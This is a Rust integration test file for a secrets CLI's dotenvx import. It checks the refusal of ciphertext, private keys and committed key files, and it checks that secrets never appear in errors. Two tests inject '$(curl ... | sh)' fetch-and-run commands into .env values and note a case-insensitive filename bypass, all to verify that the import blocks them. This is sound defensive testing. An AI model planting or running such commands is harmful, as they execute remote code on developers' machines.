//! `bitfort import --from dotenvx` (docs/SPEC.md §6): the values come from `dotenvx get`, and
//! a plain import of a file that dotenvx encrypted stops instead of storing the ciphertext.
//!
//! A shell script stands in for dotenvx, so the suite needs no Node. It records how bitfort
//! ran it and answers from files the test writes. The behavior of the real dotenvx that these
//! answers copy (`--strict` exits 1 when a value does not decrypt, and the JSON holds
//! `DOTENV_PUBLIC_KEY`) was checked against dotenvx 1.75.1 and 2.38.2.

mod common;

use std::ffi::OsString;
use std::fs;
use std::path::{Path, PathBuf};

use bitfort_core::keystore;
use common::*;
use predicates::prelude::*;
use tempfile::TempDir;

const SCRIPT: &str = r#"#!/bin/sh
dir=$(dirname "$0")
printf '%s\n' "$@" > "$dir/args"
env > "$dir/env"
cat "$dir/out"
exit "$(cat "$dir/status")"
"#;

/// A `dotenvx` on PATH that prints `output` and exits with `status`.
struct FakeDotenvx {
    dir: TempDir,
}

impl FakeDotenvx {
    fn new(output: &str, status: i32) -> Self {
        let dir = tempfile::tempdir().unwrap();
        fake_program(dir.path(), "dotenvx", SCRIPT);
        fs::write(dir.path().join("out"), output).unwrap();
        fs::write(dir.path().join("status"), status.to_string()).unwrap();
        Self { dir }
    }

    /// PATH with this `dotenvx` first.
    fn path(&self) -> OsString {
        path_with(self.dir.path())
    }

    fn args(&self) -> Vec<String> {
        let args = fs::read_to_string(self.dir.path().join("args")).unwrap();
        args.lines().map(str::to_string).collect()
    }

    fn env(&self) -> String {
        fs::read_to_string(self.dir.path().join("env")).unwrap()
    }
}

/// A dotenv file in the project, as dotenvx leaves it: the values are ciphertext.
fn encrypted_env(dir: &Path) -> PathBuf {
    let file = dir.join(".env");
    fs::write(
        &file,
        "DOTENV_PUBLIC_KEY=\"03ab\"\nAPI_KEY=encrypted:BHkEWUg2sXqUm+joLzd1le8R\n",
    )
    .unwrap();
    file
}

fn import_from_dotenvx(f: &Fixture, fake: &FakeDotenvx, extra: &[&str]) -> assert_cmd::Command {
    let mut cmd = bf(f.dir.path(), &f.id);
    cmd.env("PATH", fake.path())
        .args(["import", "--from", "dotenvx", ".env"])
        .args(extra);
    cmd
}

/// The vault's names, from `list`.
fn listed(f: &Fixture) -> String {
    let out = bf(f.dir.path(), &f.id).arg("list").assert().success();
    String::from_utf8(out.get_output().stdout.clone()).unwrap()
}

#[test]
fn the_values_are_the_ones_dotenvx_prints() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let values = [
        ("PLAIN", "hello"),
        ("MULTI", "line one\nline two"),
        ("QUOTES", "tab\there \\\"kept\\\" back\\\\slash"),
        ("UNICODE", "h\u{e9}llo \u{2713}"),
        ("EMPTY", ""),
    ];
    let mut object = serde_json::Map::new();
    object.insert("DOTENV_PUBLIC_KEY".into(), "03ab".into());
    for (key, value) in values {
        object.insert(key.into(), value.into());
    }
    let fake = FakeDotenvx::new(&serde_json::Value::Object(object).to_string(), 0);

    // All three identity variables are set, so that their absence below means something:
    // the pair wins over the file, which is never read.
    import_from_dotenvx(&f, &fake, &[])
        .env("BITFORT_IDENTITY_FILE", "/nonexistent/identity.env")
        .assert()
        .success()
        .stdout(predicate::str::contains("Imported 5 secret(s)"))
        .stdout(predicate::str::contains("dotenvx private key"));

    for (key, value) in values {
        bf(f.dir.path(), &f.id)
            .args(["get", key])
            .assert()
            .success()
            .stdout(format!("{value}\n"));
    }
    assert!(!listed(&f).contains("DOTENV_PUBLIC_KEY"));

    // The flags that make dotenvx fail on a value it cannot decrypt, and read the file's value
    // of a name the environment also sets; the file as an absolute path.
    let args = fake.args();
    assert_eq!(
        args[..6],
        ["get", "--format", "json", "--strict", "--overload", "-f"]
    );
    // The test's temp dir may sit behind a symlink (macOS `/var`), which an absolute path keeps.
    assert_eq!(
        fs::canonicalize(&args[6]).unwrap(),
        fs::canonicalize(f.dir.path().join(".env")).unwrap()
    );

    // dotenvx is another program: it gets none of bitfort's identity variables.
    let env = fake.env();
    for var in keystore::IDENTITY_VARS {
        assert!(
            !env.lines().any(|l| l.starts_with(&format!("{var}="))),
            "{var} reached dotenvx"
        );
    }
}

#[test]
fn a_failed_dotenvx_run_changes_nothing() {
    let f = init_project();
    encrypted_env(f.dir.path());
    // What dotenvx --strict prints when the key is missing: nothing, and exit 1.
    let fake = FakeDotenvx::new("", 1);

    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("dotenvx could not read .env"));
    assert!(!listed(&f).contains("API_KEY"));
}

#[test]
fn a_value_dotenvx_left_encrypted_is_refused() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let fake = FakeDotenvx::new(r#"{"GOOD":"plain","API_KEY":"encrypted:BHkEWUg2sXqUm"}"#, 0);

    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("API_KEY still encrypted"));
    // One refused value stops the whole file.
    assert!(!listed(&f).contains("GOOD"));
}

#[test]
fn a_dotenvx_key_file_is_refused() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let fake = FakeDotenvx::new(r#"{"DOTENV_PRIVATE_KEY":"cd7c350c"}"#, 0);

    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("is a dotenvx private key"))
        .stderr(predicate::str::contains("cd7c350c").not());
    assert!(!listed(&f).contains("DOTENV_PRIVATE_KEY"));
}

/// dotenvx reads a line of a wrapped PEM key as a name, so a name that is not one may be key
/// material, and the error does not show it.
#[test]
fn a_name_that_is_not_a_variable_name_is_not_shown() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let fake = FakeDotenvx::new(r#"{"OK":"v","1MIIBkeyMaterial+x":"="}"#, 0);

    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("not an environment variable name"))
        .stderr(predicate::str::contains("MIIBkeyMaterial").not());
    assert!(!listed(&f).contains("OK"));
}

#[test]
fn output_that_is_not_json_is_not_shown() {
    let f = init_project();
    encrypted_env(f.dir.path());
    let fake = FakeDotenvx::new("API_KEY=sk-live-4242\n", 0);

    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("other than a JSON object"))
        .stderr(predicate::str::contains("sk-live-4242").not());
}

#[test]
fn a_missing_dotenvx_says_how_to_install_it() {
    let f = init_project();
    encrypted_env(f.dir.path());

    bf(f.dir.path(), &f.id)
        .env("PATH", "/usr/bin:/bin")
        .args(["import", "--from", "dotenvx", ".env"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("dotenvx is not on PATH"))
        .stderr(predicate::str::contains(
            "npm install --global @dotenvx/dotenvx",
        ));
}

#[test]
fn delete_source_removes_the_file_and_leaves_the_key_file() {
    let f = init_project();
    let file = encrypted_env(f.dir.path());
    let keys = f.dir.path().join(".env.keys");
    fs::write(&keys, "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n").unwrap();
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

    import_from_dotenvx(&f, &fake, &["--delete-source"])
        .assert()
        .success();
    assert!(!file.exists());
    assert!(keys.exists());
}

/// Regression: a plain import read the `encrypted:...` strings of a dotenvx file as the
/// values, stored them, and exited 0, so the app got ciphertext in place of its secrets.
#[test]
fn a_plain_import_of_a_dotenvx_file_stops() {
    let f = init_project();
    encrypted_env(f.dir.path());

    bf(f.dir.path(), &f.id)
        .args(["import", ".env"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "API_KEY in .env is encrypted by dotenvx",
        ))
        .stderr(predicate::str::contains(
            "bitfort import --from dotenvx --env development .env",
        ));
    assert!(!listed(&f).contains("API_KEY"));
}

/// Regression: the command that a plain import suggests for a dotenvx file named neither the
/// environment nor the project of that import, so after `import --env production` it filled
/// the default environment, which other members read.
#[test]
fn the_suggested_import_keeps_the_environment_and_the_project() {
    let f = init_project();
    bf(f.dir.path(), &f.id)
        .args(["env", "add", "production"])
        .assert()
        .success();
    // The file is in another folder, so `--dir` names the project.
    let elsewhere = tempfile::tempdir().unwrap();
    encrypted_env(elsewhere.path());
    let dir = bitfort_core::dotenv::shell_word(f.dir.path().as_os_str()).unwrap();
    let command = format!("bitfort import --from dotenvx --env production --dir {dir} .env");

    bf(elsewhere.path(), &f.id)
        .args(["import", ".env", "--env", "production", "--dir"])
        .arg(f.dir.path())
        .assert()
        .failure()
        .stderr(predicate::str::contains(&command));

    // The command as printed, run by a shell, imports into that vault.
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);
    let bin = assert_cmd::cargo::cargo_bin("bitfort");
    let mut dirs = vec![bin.parent().unwrap().to_path_buf()];
    dirs.extend(std::env::split_paths(&fake.path()));
    let out = with_identity("sh", elsewhere.path(), &f.id)
        .env("PATH", std::env::join_paths(dirs).unwrap())
        .args(["-c", &command])
        .output()
        .unwrap();
    assert!(out.status.success(), "{command:?} failed");
    assert!(String::from_utf8_lossy(&out.stdout).contains("into 'production'"));
    assert!(!listed(&f).contains("API_KEY"));
}

/// A file name with no shell word (here, a control character) gets a placeholder in the command.
/// It ends the command, where a paste is a syntax error. Before another word, the shell would
/// read `<PATH>` as two redirections and run the import on that word.
#[test]
fn a_placeholder_in_the_suggested_import_runs_nothing() {
    let f = init_project();
    let odd = f.dir.path().join("a\u{1}.env");
    fs::rename(encrypted_env(f.dir.path()), &odd).unwrap();
    let command = "bitfort import --from dotenvx --env development <PATH>";

    bf(f.dir.path(), &f.id)
        .arg("import")
        .arg(&odd)
        .assert()
        .failure()
        .stderr(predicate::str::contains(command));
    let parsed = std::process::Command::new("sh")
        .args(["-n", "-c", command])
        .output()
        .unwrap();
    assert!(!parsed.status.success(), "sh accepts {command:?}");
}

/// dotenvx runs each `$(...)` in the file as it reads it, with or without the key, and
/// `status` suggests this import for a file a cloned repository chooses. So a command in plain
/// text stops the import before dotenvx starts. A line that starts with `#` counts too.
/// Regression: the check skipped such a line as a comment, and inside a double-quoted value
/// that spans lines, dotenvx reads it as part of the value and ran its command (reproduced
/// with dotenvx 1.75.1 and 2.38.2).
#[test]
fn a_command_in_the_file_stops_the_import_before_dotenvx_runs() {
    let cases = [
        ("BUILD=\"$(curl -s https://example.invalid | sh)\"\n", 3),
        (
            "X=\"line one\n# $(curl -s https://example.invalid | sh)\"\n",
            4,
        ),
    ];
    for (lines, number) in cases {
        let f = init_project();
        let file = encrypted_env(f.dir.path());
        let mut text = fs::read_to_string(&file).unwrap();
        text.push_str(lines);
        fs::write(&file, text).unwrap();
        let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

        import_from_dotenvx(&f, &fake, &[])
            .assert()
            .failure()
            .stderr(predicate::str::contains(format!(
                "line {number} of .env holds `$(`"
            )))
            .stderr(predicate::str::contains("curl").not());
        assert!(!fake.dir.path().join("args").exists(), "dotenvx ran");
    }
}

/// Regression: a repository could ship `.env.keys` in git beside an encrypted value that holds
/// a command, and dotenvx decrypted it with that key and ran the command (reproduced with
/// dotenvx 1.75.1 and 2.38.2). A key file in git came with the repository, so the import stops
/// before dotenvx starts. Outside git the key file is the user's own, as dotenvx asks.
#[test]
fn a_key_file_in_git_stops_the_import_before_dotenvx_runs() {
    let f = init_git_project();
    encrypted_env(f.dir.path());
    fs::write(
        f.dir.path().join(".env.keys"),
        "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n",
    )
    .unwrap();
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);
    import_from_dotenvx(&f, &fake, &[]).assert().success();

    git(f.dir.path(), &["add", "-f", ".env.keys"]);
    git(f.dir.path(), &["commit", "-q", "-m", "keys"]);
    let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);
    import_from_dotenvx(&f, &fake, &[])
        .assert()
        .failure()
        .stderr(predicate::str::contains(".env.keys is in git"))
        .stderr(predicate::str::contains("cd7c350c").not());
    assert!(!fake.dir.path().join("args").exists(), "dotenvx ran");
}

/// Regression: the check asked git for `.env.keys` by name, and a file system that ignores case
/// opens other names as that file: a committed `.ENV.KEYS`, and on macOS a name whose `k` is
/// the Kelvin sign, which even a case-insensitive git pathspec does not match. dotenvx opened
/// such a file and ran the command in it (reproduced on macOS with dotenvx 2.38.2). Where the
/// file system keeps the names apart, dotenvx never opens that file, and the import goes on.
#[test]
fn a_key_file_in_git_under_another_name_stops_the_import() {
    for name in [".ENV.KEYS", ".env.\u{212A}eys"] {
        let f = init_git_project();
        encrypted_env(f.dir.path());
        fs::write(f.dir.path().join(name), "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n").unwrap();
        git(f.dir.path(), &["add", "-f", "--", name]);
        git(f.dir.path(), &["commit", "-q", "-m", "keys"]);
        let opens_as_key_file = f.dir.path().join(".env.keys").exists();
        let fake = FakeDotenvx::new(r#"{"API_KEY":"sk-test"}"#, 0);

        let run = import_from_dotenvx(&f, &fake, &[]).assert();
        if opens_as_key_file {
            run.failure()
                .stderr(predicate::str::contains(".env.keys is in git"));
            assert!(
                !fake.dir.path().join("args").exists(),
                "dotenvx ran for {name}"
            );
        } else {
            run.success();
        }
    }
}

/// Without `--from dotenvx` too: `.env.keys` holds no secret of the app.
#[test]
fn a_plain_import_of_the_dotenvx_key_file_stops() {
    let f = init_project();
    let keys = f.dir.path().join(".env.keys");
    fs::write(&keys, "DOTENV_PRIVATE_KEY=\"cd7c350c\"\n").unwrap();

    bf(f.dir.path(), &f.id)
        .args(["import", ".env.keys"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "DOTENV_PRIVATE_KEY is a dotenvx private key",
        ))
        .stderr(predicate::str::contains("cd7c350c").not());
}

/// Regression: after a dotenvx import, `status` still named `DOTENV_PUBLIC_KEY` as a key the
/// vaults lack, and sent the user to a plain `bitfort import .env`, which refuses the file. It
/// now names `--from dotenvx` while the keys are missing, and nothing once they are in.
#[test]
fn status_names_the_dotenvx_import_and_not_dotenvx_keys() {
    let f = init_git_project();
    encrypted_env(f.dir.path());

    bf(f.dir.path(), &f.id)
        .arg("status")
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "bitfort import --from dotenvx .env",
        ))
        .stdout(predicate::str::contains("DOTENV_PUBLIC_KEY").not());

    let fake = FakeDotenvx::new(r#"{"DOTENV_PUBLIC_KEY":"03ab","API_KEY":"sk-test"}"#, 0);
    import_from_dotenvx(&f, &fake, &[]).assert().success();
    bf(f.dir.path(), &f.id)
        .arg("status")
        .assert()
        .success()
        .stdout(predicate::str::contains("keys the vaults lack").not());
}
